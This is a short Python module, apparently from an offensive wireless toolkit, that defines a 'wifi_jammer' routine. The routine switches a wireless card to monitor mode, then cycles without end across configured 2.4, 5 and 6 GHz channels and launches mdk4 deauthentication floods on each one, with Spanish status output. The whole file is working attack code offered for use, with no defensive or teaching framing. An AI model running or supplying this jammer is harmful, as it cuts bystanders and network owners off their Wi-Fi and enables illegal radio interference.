from ..core.utils import run_cmd, log, load_config
import asyncio

async def wifi_jammer(band="all", method="mdk4"):
    config = load_config()
    interface = config['wifi']['interface']
    channels = []
    if band in ["2.4", "all"]:
        channels += config['wifi']['channels']['2_4ghz']
    if band in ["5", "all"]:
        channels += config['wifi']['channels']['5ghz']
    if band in ["6", "all"]:
        channels += config['wifi']['channels']['6ghz']

    await run_cmd(['ip', 'link', 'set', interface, 'down'])
    await run_cmd(['iw', 'dev', interface, 'set', 'type', 'monitor'])
    await run_cmd(['ip', 'link', 'set', interface, 'up'])

    cycle = 0
    try:
        while True:
            for ch in channels:
                await run_cmd(['iw', 'dev', interface, 'set', 'channel', str(ch)])
                if method == "mdk4":
                    await run_cmd(['mdk4', interface, 'd', '-c', str(ch)])
                await asyncio.sleep(0.1)
            cycle += 1
            print(f"[JAM] Ciclo {cycle} - {len(channels)} canales", end='\r')
    except KeyboardInterrupt:
        await run_cmd(['iw', 'dev', interface, 'set', 'type', 'managed'])
        log("Jammer WiFi detenido.")